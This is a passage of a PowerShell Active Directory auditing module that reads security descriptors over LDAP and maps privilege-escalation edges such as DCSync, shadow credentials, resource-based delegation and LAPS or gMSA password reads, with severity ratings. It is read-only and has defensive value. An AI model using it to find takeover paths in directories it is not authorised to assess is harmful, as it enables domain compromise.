    $rest = ($Mask -band (-bnot $known))
    if ($rest -ne 0) { $names.Add(('0x{0:x8}' -f $rest)) }
    return ($names -join ', ')
}

function Get-FdaAttributeValue {
    <#
    .SYNOPSIS
        First value of an attribute on a directory object, or $null.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$DirectoryObject,
        [Parameter(Mandatory = $true)][string]$Name
    )
    $values = $DirectoryObject.Attributes[$Name]
    if ($null -eq $values -or $values.Count -eq 0) { return $null }
    return $values[0]
}

function Get-FdaSidList {
    <#
    .SYNOPSIS
        Every SID in a multi-valued SID attribute (tokenGroups, sIDHistory) as strings.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$DirectoryObject,
        [Parameter(Mandatory = $true)][string]$Name
    )
    $values = $DirectoryObject.Attributes[$Name]
    $result = New-Object System.Collections.Generic.List[string]
    if ($null -eq $values) { return }
    foreach ($value in @($values)) {
        $sidText = Get-FdaSidValue -Bytes $value
        if ($sidText) { $result.Add($sidText) }
    }
    return $result.ToArray()
}

# =====================================================================
# Region 4: schema
# =====================================================================

function New-FdaSchemaMap {
    <#
    .SYNOPSIS
        Merges directory schema rows with the fallback table. Directory values win.
    #>
    [CmdletBinding()]
    param(
        [AllowEmptyCollection()][object[]]$AttributeRows = @(),
        [AllowEmptyCollection()][object[]]$RightRows = @(),
        [hashtable]$Fallback
    )
    $map = @{ Attribute = @{}; Right = @{}; Source = 'merged' }
    if ($null -ne $Fallback) {
        foreach ($key in @($Fallback.Attribute.Keys)) { $map.Attribute[$key] = $Fallback.Attribute[$key] }
        foreach ($key in @($Fallback.Right.Keys)) { $map.Right[$key] = $Fallback.Right[$key] }
    }
    foreach ($row in $AttributeRows) {
        $name = Get-FdaAttributeValue -DirectoryObject $row -Name 'lDAPDisplayName'
        $bytes = Get-FdaAttributeValue -DirectoryObject $row -Name 'schemaIDGUID'
        if ($name -and ($bytes -is [byte[]]) -and $bytes.Length -eq 16) {
            $map.Attribute[[string]$name] = [guid]::new($bytes)
        }
    }
    foreach ($row in $RightRows) {
        $name = Get-FdaAttributeValue -DirectoryObject $row -Name 'name'
        $guidText = Get-FdaAttributeValue -DirectoryObject $row -Name 'rightsGUID'
        if ($name -and $guidText) {
            try { $map.Right[[string]$name] = [guid][string]$guidText } catch { }
        }
    }
    return $map
}

function Resolve-FdaSchema {
    <#
    .SYNOPSIS
        Reads the attribute and extended-right GUIDs the catalog needs, merged with the fallback.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$SchemaNc,
        [Parameter(Mandatory = $true)][string]$ConfigurationNc
    )
    $names = @(
        'member', 'servicePrincipalName', 'gPLink', 'gPCFileSysPath', 'msDS-KeyCredentialLink',
        'msDS-AllowedToActOnBehalfOfOtherIdentity', 'ms-Mcs-AdmPwd', 'adminDescription',
        'msLAPS-Password', 'msLAPS-EncryptedPassword', 'msLAPS-EncryptedPasswordHistory', 'msLAPS-EncryptedDSRMPassword'
    )
    $clauses = @($names | ForEach-Object { '(lDAPDisplayName=' + $_ + ')' })
    $filter = '(&(objectClass=attributeSchema)(|' + ($clauses -join '') + '))'
    $attributeRows = @(Search-FdaLdap -Connection $Connection -BaseDn $SchemaNc -Filter $filter -Attributes @('lDAPDisplayName', 'schemaIDGUID'))
    $rightRows = @(Search-FdaLdap -Connection $Connection -BaseDn ('CN=Extended-Rights,' + $ConfigurationNc) -Filter '(&(objectClass=controlAccessRight)(rightsGUID=*))' -Attributes @('name', 'rightsGUID'))
    return (New-FdaSchemaMap -AttributeRows $attributeRows -RightRows $rightRows -Fallback (Get-FdaFallbackSchema))
}

# =====================================================================
# Region 5: nodes and edges
# =====================================================================

function Get-FdaClassKeyword {
    <#
    .SYNOPSIS
        One keyword per object. A gMSA also carries computer and user; a GPO also carries container.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][AllowEmptyCollection()][string[]]$ObjectClass)
    $set = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($item in $ObjectClass) { $null = $set.Add([string]$item) }
    if ($set.Contains('msDS-GroupManagedServiceAccount') -or $set.Contains('msDS-DelegatedManagedServiceAccount')) { return 'gmsa' }
    if ($set.Contains('groupPolicyContainer')) { return 'gpo' }
    if ($set.Contains('organizationalUnit')) { return 'ou' }
    if ($set.Contains('domainDNS')) { return 'domain' }
    if ($set.Contains('computer')) { return 'computer' }
    if ($set.Contains('user')) { return 'user' }
    if ($set.Contains('group')) { return 'group' }
    if ($set.Contains('container')) { return 'container' }
    return 'other'
}

function ConvertTo-FdaNode {
    <#
    .SYNOPSIS
        Normalises a directory object into the node shape the edge rules and the report use.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)]$DirectoryObject)

    $attributes = $DirectoryObject.Attributes
    $class = 'other'
    $classValues = $attributes['objectClass']
    if ($null -ne $classValues -and $classValues.Count -gt 0) {
        $class = Get-FdaClassKeyword -ObjectClass @($classValues | ForEach-Object { [string]$_ })
    }

    $sid = Get-FdaSidValue -Bytes (Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'objectSid')

    $name = $null
    $sam = Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'sAMAccountName'
    if ($sam) { $name = [string]$sam }
    if (-not $name) {
        $plain = Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'name'
        if ($plain) { $name = [string]$plain }
    }
    $dn = [string]$DirectoryObject.Dn
    if (-not $name -and $dn -match '^CN=([^,]+)') { $name = $Matches[1] }
    if (-not $name) { $name = $dn }

    $userAccountControl = 0
    $uacValue = Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'userAccountControl'
    if ($null -ne $uacValue) { $userAccountControl = [long]$uacValue }

    $adminCount = $null
    $adminValue = Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'adminCount'
    if ($null -ne $adminValue) { $adminCount = [int]$adminValue }

    $dnsHost = $null
    $dnsValue = Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'dNSHostName'
    if ($dnsValue) { $dnsHost = [string]$dnsValue }

    $gpcPath = $null
    $gpcValue = Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'gPCFileSysPath'
    if ($gpcValue) { $gpcPath = [string]$gpcValue }

    $displayName = $null
    $displayValue = Get-FdaAttributeValue -DirectoryObject $DirectoryObject -Name 'displayName'
    if ($displayValue) { $displayName = [string]$displayValue }

    $gpoGuid = $null
    if ($class -eq 'gpo' -and $dn -match '^CN=\{([0-9a-fA-F-]{36})\}') { $gpoGuid = $Matches[1] }

    return [pscustomobject]@{
        Dn                 = $dn
        Sid                = $sid
        Class              = $class
        Name               = $name
        DnsHost            = $dnsHost
        AdminCount         = $adminCount
        UserAccountControl = $userAccountControl
        IsDomainController = (($class -eq 'computer') -and (($userAccountControl -band 0x2000) -ne 0))
        GpcFileSysPath     = $gpcPath
        DisplayName        = $displayName
        GpoGuid            = $gpoGuid
    }
}

function Get-FdaTargetSensitivity {
    <#
    .SYNOPSIS
        Protected or Standard. A Protected target raises an edge's severity by one level.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Node,
        [string]$DomainSid
    )
    if ($Node.Class -eq 'domain' -or $Node.IsDomainController) { return 'Protected' }
    if ($null -ne $Node.AdminCount -and $Node.AdminCount -eq 1) { return 'Protected' }
    if ($Node.Sid) {
        if ($Node.Sid -match '^S-1-5-32-(544|548|549|550|551|569)$') { return 'Protected' }
        if ($DomainSid -and $Node.Sid.StartsWith($DomainSid + '-', [System.StringComparison]::OrdinalIgnoreCase)) {
            $split = Split-FdaSid -Sid $Node.Sid
            if (@(500, 502, 512, 516, 518, 519, 526, 527) -contains $split.Rid) { return 'Protected' }
        }
    }
    return 'Standard'
}

function Get-FdaSeverity {
    <#
    .SYNOPSIS
        Final severity: base severity of the edge, raised one level on a Protected target.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Edge,
        [Parameter(Mandatory = $true)][ValidateSet('Protected', 'Standard')][string]$Sensitivity
    )
    $base = @{
        'GenericAll'                      = 'High'
        'AddMember'                       = 'High'
        'WriteDacl'                       = 'High'
        'ForceChangePassword'             = 'High'
        'AddKeyCredential'                = 'High'
        'AddAllowedToAct'                 = 'High'
        'DCSync'                          = 'Critical'
        'WriteGPLink'                     = 'High'
        'WriteGPCFileSysPath'             = 'High'
        'ReadGMSAPassword'                = 'High'
        'DS-Replication-Get-Changes'      = 'High'
        'DS-Replication-Get-Changes-All'  = 'High'
        'GenericWrite'                    = 'Medium'
        'WriteOwner'                      = 'Medium'
        'Owns'                            = 'Medium'
        'ReadLAPSPassword'                = 'Medium'
        'WriteSPN'                        = 'Low'
    }
    $level = $base[$Edge]
    if (-not $level) { $level = 'Low' }
    if ($level -eq 'Critical') { return 'Critical' }
    if ($Sensitivity -eq 'Protected') {
        if ($level -eq 'High') { return 'Critical' }
        if ($level -eq 'Medium') { return 'High' }
    }
    return $level
}

function New-FdaEdgeRecord {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Edge,
        [Parameter(Mandatory = $true)][string]$TrusteeSid,
        [Parameter(Mandatory = $true)]$Node,
        [Parameter(Mandatory = $true)][string]$Sensitivity,
        [bool]$IsInherited
    )
    $notes = @{
        'GenericAll'                      = 'full control'
        'WriteDacl'                       = 'can rewrite the DACL'
        'WriteOwner'                      = 'can take ownership'
        'Owns'                            = 'is the owner'
        'GenericWrite'                    = 'write any attribute'
        'AddMember'                       = "write on 'member'"
        'ForceChangePassword'             = 'reset the password'
        'WriteSPN'                        = "write on 'servicePrincipalName'"
        'AddKeyCredential'                = 'shadow credentials'
        'AddAllowedToAct'                 = 'resource-based constrained delegation'
        'DCSync'                          = 'replicate directory changes'
        'DS-Replication-Get-Changes'      = 'half of DCSync'
        'DS-Replication-Get-Changes-All'  = 'half of DCSync'
        'ReadLAPSPassword'                = 'read the LAPS password'
        'ReadGMSAPassword'                = 'all extended rights'
        'WriteGPLink'                     = 'write GPO links'
        'WriteGPCFileSysPath'             = 'edit the GPO'
    }
    $note = $notes[$Edge]
    if (-not $note) { $note = '' }
    return [pscustomobject]@{
        Edge         = $Edge
        Severity     = (Get-FdaSeverity -Edge $Edge -Sensitivity $Sensitivity)
        Trustee      = ''
        TrusteeSid   = $TrusteeSid
        Target       = ''
        TargetSid    = $Node.Sid
        TargetClass  = $Node.Class
        TargetDn     = $Node.Dn
        Sensitivity  = $Sensitivity
        IsInherited  = $IsInherited
        Notes        = $note
    }
}

function New-FdaOtherRecord {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$TrusteeSid,
        [Parameter(Mandatory = $true)][int]$Mask,
        [Parameter(Mandatory = $true)][guid]$ObjectType,
        [Parameter(Mandatory = $true)][bool]$IsInherited,
        [Parameter(Mandatory = $true)]$Node
    )
    # Trustee, Target, Rights and ObjectTypeName are filled when the record is printed.
    return [pscustomobject]@{
        TrusteeSid     = $TrusteeSid
        Trustee        = ''
        Mask           = $Mask
        Rights         = ''
        ObjectType     = $ObjectType
        ObjectTypeName = ''
        IsInherited    = $IsInherited
        TargetSid      = $Node.Sid
        Target         = ''
        TargetDn       = $Node.Dn
        TargetClass    = $Node.Class
    }
}

function Get-FdaEdgesForNode {
    <#
    .SYNOPSIS
        Applies the edge catalog to one object's descriptor.
    .DESCRIPTION
        Rules, in order: skip inherit-only ACEs; count and skip Deny ACEs; a trustee of SELF becomes
        the object's own SID; with -TrusteeSids keep only those trustees; an ACE with none of the
        interesting bits goes straight to Other (ReadProperty is in that mask because a LAPS read is
        ReadProperty on a LAPS GUID); then the catalog itself. DCSync is decided per trustee after the
        loop, the descriptor owner gives Owns, and GenericAll absorbs the trustee's other edges.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Node,
        [Parameter(Mandatory = $true)]$Descriptor,
        [Parameter(Mandatory = $true)][hashtable]$Schema,
        [string]$DomainSid,
        [AllowNull()][string[]]$TrusteeSids
    )

    $edges = New-Object System.Collections.Generic.List[object]
    $other = New-Object System.Collections.Generic.List[object]
    $denyCount = 0

    $useFilter = ($null -ne $TrusteeSids -and $TrusteeSids.Count -gt 0)
    $filter = $null
    if ($useFilter) {
        $filter = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
        foreach ($sid in $TrusteeSids) { $null = $filter.Add($sid) }
    }

    $sensitivity = Get-FdaTargetSensitivity -Node $Node -DomainSid $DomainSid
    $class = $Node.Class
    $isPrincipal = ($class -eq 'user' -or $class -eq 'computer' -or $class -eq 'group' -or $class -eq 'gmsa')
    $isGplinkTarget = ($class -eq 'ou' -or $class -eq 'domain')

    $aMember = $Schema.Attribute['member']
    $aSpn = $Schema.Attribute['servicePrincipalName']
    $aGplink = $Schema.Attribute['gPLink']
    $aGpc = $Schema.Attribute['gPCFileSysPath']
    $aKeyCredential = $Schema.Attribute['msDS-KeyCredentialLink']
    $aAllowedToAct = $Schema.Attribute['msDS-AllowedToActOnBehalfOfOtherIdentity']
    $rForceChangePassword = $Schema.Right['User-Force-Change-Password']
    $rGetChanges = $Schema.Right['DS-Replication-Get-Changes']
    $rGetChangesAll = $Schema.Right['DS-Replication-Get-Changes-All']
    $lapsGuids = @(Get-FdaLapsGuids -Schema $Schema)
    $hasLaps = ($lapsGuids.Count -gt 0)

    $getChangesSeen = @{}
    $getChangesAllSeen = @{}

    foreach ($ace in $Descriptor.Aces) {
        if ($ace.IsInheritOnly) { continue }
        if ($ace.Qualifier -eq 'Deny') { $denyCount++; continue }

        $trustee = $ace.TrusteeSid
        if ($trustee -eq 'S-1-5-10') {
            if (-not $Node.Sid) { continue }
            $trustee = $Node.Sid
        }
        if ($useFilter -and -not $filter.Contains($trustee)) { continue }

        # A right the object holds on itself (usually a SELF ace: reset own password, validated writes)
        # is never an escalation edge by itself. It is kept as an Other record, never dropped.
        if ($Node.Sid -and $trustee -eq $Node.Sid) {
            $other.Add((New-FdaOtherRecord -TrusteeSid $trustee -Mask $ace.Mask -ObjectType $ace.ObjectType -IsInherited $ace.IsInherited -Node $Node))
            continue
        }

        $mask = $ace.Mask
        $objectType = $ace.ObjectType
        $typeEmpty = ($objectType -eq [guid]::Empty)
        $inherited = $ace.IsInherited

        if (-not (Test-FdaMaskHas -Mask $mask -Right 0x500C0130)) {
            $other.Add((New-FdaOtherRecord -TrusteeSid $trustee -Mask $mask -ObjectType $objectType -IsInherited $inherited -Node $Node))
            continue
        }

        $genericAll = (($mask -band 0x10000000) -ne 0)
        $genericWrite = (($mask -band 0x40000000) -ne 0)
        $writeProperty = (($mask -band 0x00000020) -ne 0)
        $readProperty = (($mask -band 0x00000010) -ne 0)
        $extendedRight = (($mask -band 0x00000100) -ne 0)
        $writeAll = ($writeProperty -or $genericWrite)

        # Replication rights on the domain object are decided per trustee after the loop.
        $replicationTracked = $false
        if ($class -eq 'domain' -and ($extendedRight -or ($typeEmpty -and $genericAll))) {
            if ($typeEmpty) {
                $getChangesSeen[$trustee] = $true
                $getChangesAllSeen[$trustee] = $true
                $replicationTracked = $true
            }
            elseif ($rGetChanges -and $objectType -eq $rGetChanges) {
                $getChangesSeen[$trustee] = $true
                $replicationTracked = $true
            }
            elseif ($rGetChangesAll -and $objectType -eq $rGetChangesAll) {
                $getChangesAllSeen[$trustee] = $true
                $replicationTracked = $true
            }
        }

        $names = New-Object System.Collections.Generic.List[string]
        if ($genericAll) { $names.Add('GenericAll') }
        if ($typeEmpty -and (($mask -band 0x00040000) -ne 0)) { $names.Add('WriteDacl') }
        if ($typeEmpty -and (($mask -band 0x00080000) -ne 0)) { $names.Add('WriteOwner') }

        # Write on all attributes, or a generic write, means "writes every attribute" for principals.
        if ($isPrincipal -and ($genericWrite -or ($typeEmpty -and $writeProperty))) { $names.Add('GenericWrite') }

        if ($typeEmpty) {
            if ($writeAll -and $isGplinkTarget -and $aGplink) { $names.Add('WriteGPLink') }
            if ($writeAll -and ($class -eq 'gpo') -and $aGpc) { $names.Add('WriteGPCFileSysPath') }
            if ($extendedRight -and ($class -eq 'user')) { $names.Add('ForceChangePassword') }
            if (($extendedRight -or $genericAll) -and ($class -eq 'computer') -and $hasLaps) { $names.Add('ReadLAPSPassword') }
            if (($extendedRight -or $genericAll) -and ($class -eq 'gmsa')) { $names.Add('ReadGMSAPassword') }
        }
        else {
            if ($writeProperty -and ($class -eq 'group') -and $aMember -and ($objectType -eq $aMember)) { $names.Add('AddMember') }
            if ($writeProperty -and ($class -eq 'user') -and $aSpn -and ($objectType -eq $aSpn)) { $names.Add('WriteSPN') }
            if ($writeProperty -and (($class -eq 'user') -or ($class -eq 'computer')) -and $aKeyCredential -and ($objectType -eq $aKeyCredential)) { $names.Add('AddKeyCredential') }
            if ($writeProperty -and ($class -eq 'computer') -and $aAllowedToAct -and ($objectType -eq $aAllowedToAct)) { $names.Add('AddAllowedToAct') }
            if ($writeProperty -and $isGplinkTarget -and $aGplink -and ($objectType -eq $aGplink)) { $names.Add('WriteGPLink') }
            if ($writeProperty -and ($class -eq 'gpo') -and $aGpc -and ($objectType -eq $aGpc)) { $names.Add('WriteGPCFileSysPath') }
            if ($extendedRight -and ($class -eq 'user') -and $rForceChangePassword -and ($objectType -eq $rForceChangePassword)) { $names.Add('ForceChangePassword') }
            if (($class -eq 'computer') -and ($readProperty -or $extendedRight) -and ($lapsGuids -contains $objectType)) { $names.Add('ReadLAPSPassword') }
        }

        if ($names.Count -eq 0) {
            if (-not $replicationTracked) {
                $other.Add((New-FdaOtherRecord -TrusteeSid $trustee -Mask $mask -ObjectType $objectType -IsInherited $inherited -Node $Node))
            }
        }
        else {
            foreach ($edgeName in $names) {
                $edges.Add((New-FdaEdgeRecord -Edge $edgeName -TrusteeSid $trustee -Node $Node -Sensitivity $sensitivity -IsInherited $inherited))
            }
        }
    }

    # DCSync: both replication rights, or "all extended rights", on the domain object.
    if ($class -eq 'domain') {
        $trustees = New-Object 'System.Collections.Generic.HashSet[string]' ([System.StringComparer]::OrdinalIgnoreCase)
        foreach ($key in @($getChangesSeen.Keys)) { $null = $trustees.Add($key) }
        foreach ($key in @($getChangesAllSeen.Keys)) { $null = $trustees.Add($key) }
        foreach ($trusteeSid in $trustees) {
            $edgeName = 'DS-Replication-Get-Changes-All'
            if ($getChangesSeen.ContainsKey($trusteeSid) -and $getChangesAllSeen.ContainsKey($trusteeSid)) { $edgeName = 'DCSync' }
            elseif ($getChangesSeen.ContainsKey($trusteeSid)) { $edgeName = 'DS-Replication-Get-Changes' }
            $edges.Add((New-FdaEdgeRecord -Edge $edgeName -TrusteeSid $trusteeSid -Node $Node -Sensitivity $sensitivity -IsInherited $false))
        }
    }

    # The owner of an object can always rewrite its DACL.
    $ownerSid = $Descriptor.OwnerSid
    if ($ownerSid -and ($ownerSid -ne $Node.Sid) -and ((-not $useFilter) -or $filter.Contains($ownerSid))) {
        $edges.Add((New-FdaEdgeRecord -Edge 'Owns' -TrusteeSid $ownerSid -Node $Node -Sensitivity $sensitivity -IsInherited $false))
    }

    # GenericAll absorbs the trustee's other edges on this target, except DCSync.
    $genericAllTrustees = @{}
    foreach ($edge in $edges) { if ($edge.Edge -eq 'GenericAll') { $genericAllTrustees[$edge.TrusteeSid] = $true } }
    if ($genericAllTrustees.Count -gt 0) {
        $kept = New-Object System.Collections.Generic.List[object]
        foreach ($edge in $edges) {
            if ($genericAllTrustees.ContainsKey($edge.TrusteeSid) -and $edge.Edge -ne 'GenericAll' -and $edge.Edge -ne 'DCSync') { continue }
            $kept.Add($edge)
        }
        $edges = $kept
    }

    return [pscustomobject]@{ Edges = @($edges.ToArray()); Other = @($other.ToArray()); DenyCount = $denyCount }
}

function New-FdaEdgeIndex {
    <#
    .SYNOPSIS
        Decodes every node's descriptor and indexes the escalation edges by trustee SID.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][AllowEmptyCollection()][object[]]$Nodes,
        [Parameter(Mandatory = $true)][hashtable]$Descriptors,
        [Parameter(Mandatory = $true)][hashtable]$Schema,
        [string]$DomainSid,
        [AllowNull()][string[]]$TrusteeSids
    )
    $index = @{}
    $allEdges = New-Object System.Collections.Generic.List[object]
    $allOther = New-Object System.Collections.Generic.List[object]
    $deny = 0
    foreach ($node in $Nodes) {
        if ($null -eq $node -or -not $node.Sid) { continue }
        $descriptor = $Descriptors[$node.Dn]
        if ($null -eq $descriptor) { continue }
        $result = Get-FdaEdgesForNode -Node $node -Descriptor $descriptor -Schema $Schema -DomainSid $DomainSid -TrusteeSids $TrusteeSids
        $deny += $result.DenyCount
        foreach ($edge in $result.Edges) {
            $allEdges.Add($edge)
            if (-not $index.ContainsKey($edge.TrusteeSid)) { $index[$edge.TrusteeSid] = New-Object System.Collections.Generic.List[object] }
            $index[$edge.TrusteeSid].Add($edge)
        }
        foreach ($record in $result.Other) { $allOther.Add($record) }
    }
    return [pscustomobject]@{ EdgeIndex = $index; Edges = @($allEdges.ToArray()); Other = @($allOther.ToArray()); DenyAcesSkipped = $deny }
}

# =====================================================================
# Region 6: LDAP
# =====================================================================

function Connect-FdaLdap {
    <#
    .SYNOPSIS
        Opens and binds one LDAP or LDAPS connection with Negotiate auth, signing and sealing on.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Server,
        [pscredential]$Credential,
        [string]$Domain,
        [switch]$Ldaps,
        [switch]$SkipCertificateCheck,
        [switch]$NoSeal
    )
    $null = Add-Type -AssemblyName System.DirectoryServices.Protocols -ErrorAction Stop

    $hostName = $Server.Trim()
    $port = 389
    if ($Ldaps) { $port = 636 }
    $identifier = [System.DirectoryServices.Protocols.LdapDirectoryIdentifier]::new($hostName, $port, $false, $false)
    $authType = [System.DirectoryServices.Protocols.AuthTypes]::Negotiate

    if ($Ldaps) {
        $connectionTypes = [System.DirectoryServices.Protocols.LdapConnectionTypes]::SecureSocketsLayer
        if ($SkipCertificateCheck) {
            $callback = [System.Net.Security.RemoteCertificateValidationCallback] {
                param($sender, $certificate, $chain, $sslPolicyErrors)
                return $true
            }
            $connection = [System.DirectoryServices.Protocols.LdapConnection]::new($identifier, $null, $authType, $connectionTypes, $callback)
        }
        else {
            $connection = [System.DirectoryServices.Protocols.LdapConnection]::new($identifier, $null, $authType, $connectionTypes)
        }
    }
    else {
        $connection = [System.DirectoryServices.Protocols.LdapConnection]::new($identifier)
    }

    $connection.AuthType = $authType
    if ($null -ne $Credential) {
        $connection.Credential = [System.Net.NetworkCredential]::new($Credential.UserName, $Credential.GetNetworkCredential().Password, $Domain)
    }
    if (-not $NoSeal) {
        $connection.SessionOptions.Sealing = $true
        $connection.SessionOptions.Signing = $true
    }
    $connection.ReferralChasing = [System.DirectoryServices.Protocols.ReferralChasingOptions]::None
    $connection.Timeout = [System.TimeSpan]::FromMinutes(2)
    $connection.Bind()
    return $connection
}

function Get-FdaRootDse {
    <#
    .SYNOPSIS
        The rootDSE facts the tool needs, as a hashtable.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)]$Connection)
    $names = @('defaultNamingContext', 'configurationNamingContext', 'schemaNamingContext', 'dnsHostName', 'rootDomainNamingContext')
    $request = [System.DirectoryServices.Protocols.SearchRequest]::new('', '(objectClass=*)', [System.DirectoryServices.Protocols.SearchScope]::Base, [string[]]$names)
    $response = [System.DirectoryServices.Protocols.SearchResponse]$Connection.SendRequest($request)
    $values = @{}
    foreach ($name in $names) { $values[$name] = $null }
    foreach ($entry in $response.Entries) {
        foreach ($name in $names) {
            if ($entry.Attributes.ContainsKey($name)) {
                $attribute = $entry.Attributes[$name]
                if ($attribute.Count -gt 0) { $values[$name] = [string]$attribute[0] }
            }
        }
    }
    return $values
}

function Invoke-FdaPagedSearch {
    <#
    .SYNOPSIS
        Calls -FetchPage with the cookie of the previous page until the cookie comes back empty.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][scriptblock]$FetchPage,
        [int]$PageSize = 1000,
        [int]$DelayMs = 0,
        [int]$MaxPages = 100000
    )
    $entries = New-Object System.Collections.Generic.List[object]
    $cookie = $null
    $pages = 0
    while ($pages -lt $MaxPages) {
        $page = & $FetchPage $cookie
        $pages++
        if ($null -ne $page) {
            if ($null -ne $page.Entries) { foreach ($entry in @($page.Entries)) { $entries.Add($entry) } }
            if ($null -ne $page.Cookie -and $page.Cookie.Length -gt 0) {
                if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }
                $cookie = $page.Cookie
                continue
            }
        }
        break
    }
    return [pscustomobject]@{ Entries = $entries.ToArray(); Pages = $pages }
}

function ConvertTo-FdaDirectoryObject {
    <#
    .SYNOPSIS
        A search entry as @{ Dn; Attributes } with lower-cased, case-insensitive attribute names.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)]$Entry)
    $attributes = @{}
    foreach ($attributeName in @($Entry.Attributes.Names)) {
        $attribute = $Entry.Attributes[[string]$attributeName]
        $values = New-Object System.Collections.Generic.List[object]
        foreach ($value in $attribute) { $values.Add($value) }
        $attributes[[string]$attributeName] = $values.ToArray()
    }
    return [pscustomobject]@{ Dn = [string]$Entry.DistinguishedName; Attributes = $attributes }
}

function Invoke-FdaSearch {
    <#
    .SYNOPSIS
        One paged LDAP search. Returns @{ Objects; Pages }.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$BaseDn,
        [string]$Filter = '(objectClass=*)',
        [string[]]$Attributes = @(),
        [ValidateSet('Base', 'OneLevel', 'Subtree')][string]$Scope = 'Subtree',
        [int]$PageSize = 1000,
        [int]$DelayMs = 0
    )
    $scopeValue = [System.DirectoryServices.Protocols.SearchScope]::$Scope
    $paged = ($Scope -ne 'Base')
    $fetch = {
        param($cookie)
        $request = [System.DirectoryServices.Protocols.SearchRequest]::new($BaseDn, $Filter, $scopeValue, [string[]]$Attributes)
        if ($paged) {
            if ($cookie) {
                $control = [System.DirectoryServices.Protocols.PageResultRequestControl]::new([int]$PageSize, [byte[]]$cookie)
            }
            else {
                $control = [System.DirectoryServices.Protocols.PageResultRequestControl]::new([int]$PageSize)
            }
            $null = $request.Controls.Add($control)
        }
        $response = [System.DirectoryServices.Protocols.SearchResponse]$Connection.SendRequest($request)
        $nextCookie = $null
        foreach ($item in $response.Controls) {
            if ($item -is [System.DirectoryServices.Protocols.PageResultResponseControl]) { $nextCookie = $item.Cookie }
        }
        return [pscustomobject]@{ Entries = @($response.Entries); Cookie = $nextCookie }
    }
    $pageResult = Invoke-FdaPagedSearch -FetchPage $fetch -PageSize $PageSize -DelayMs $DelayMs
    $objects = New-Object System.Collections.Generic.List[object]
    foreach ($entry in $pageResult.Entries) { $objects.Add((ConvertTo-FdaDirectoryObject -Entry $entry)) }
    return [pscustomobject]@{ Objects = $objects.ToArray(); Pages = $pageResult.Pages }
}

function Search-FdaLdap {
    <#
    .SYNOPSIS
        Emits one directory object per entry. Callers wrap the call in @().
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$BaseDn,
        [string]$Filter = '(objectClass=*)',
        [string[]]$Attributes = @(),
        [ValidateSet('Base', 'OneLevel', 'Subtree')][string]$Scope = 'Subtree',
        [int]$PageSize = 1000,
        [int]$DelayMs = 0
    )
    $search = Invoke-FdaSearch -Connection $Connection -BaseDn $BaseDn -Filter $Filter -Attributes $Attributes -Scope $Scope -PageSize $PageSize -DelayMs $DelayMs
    return $search.Objects
}

function Get-FdaScanFilter {
    <#
    .SYNOPSIS
        The object classes the ACL scan reads.
    #>
    [CmdletBinding()]
    param()
    return '(|(objectClass=user)(objectClass=computer)(objectClass=group)(objectClass=organizationalUnit)(objectClass=domainDNS)(objectClass=groupPolicyContainer)(objectClass=container)(objectClass=msDS-GroupManagedServiceAccount)(objectClass=foreignSecurityPrincipal))'
}

function Get-FdaScanAttributes {
    <#
    .SYNOPSIS
        The attributes the ACL scan reads per object.
    #>
    [CmdletBinding()]
    param()
    return @(
        'distinguishedName', 'sAMAccountName', 'objectSid', 'objectClass', 'nTSecurityDescriptor',
        'dNSHostName', 'gPLink', 'gPCFileSysPath', 'displayName', 'adminCount', 'userAccountControl',
        'ms-DS-MachineAccountQuota', 'name'
    )
}

# =====================================================================
# Region 7: principal resolution
# =====================================================================

function ConvertTo-FdaLdapEscaped {
    <#
    .SYNOPSIS
        Escapes the LDAP filter metacharacters (RFC 4515).
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][AllowEmptyString()][string]$String)
    $builder = New-Object System.Text.StringBuilder
    foreach ($character in $String.ToCharArray()) {
        switch ($character) {
            '*'       { $null = $builder.Append('\2a'); break }
            '('       { $null = $builder.Append('\28'); break }
            ')'       { $null = $builder.Append('\29'); break }
            '\'       { $null = $builder.Append('\5c'); break }
            ([char]0) { $null = $builder.Append('\00'); break }
            default   { $null = $builder.Append($character) }
        }
    }
    return $builder.ToString()
}

function Get-FdaPrincipalFilter {
    <#
    .SYNOPSIS
        Turns an identity (DN, SID, DOM\name, UPN or bare name) into an LDAP filter or a base DN.
    .DESCRIPTION
        Throws for a principal of another domain: the tool reads one domain per run.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][AllowEmptyString()][string]$Identity,
        [string]$DomainDns,
        [string]$DomainNetbios,
        [string]$DomainSid
    )
    $id = $Identity.Trim()
    if (-not $id) { throw 'The identity is empty.' }

    if ($id -match '^(CN|OU|DC)=') {
        return [pscustomobject]@{ Filter = '(objectClass=*)'; Base = $id; IsDn = $true; Name = $null }
    }
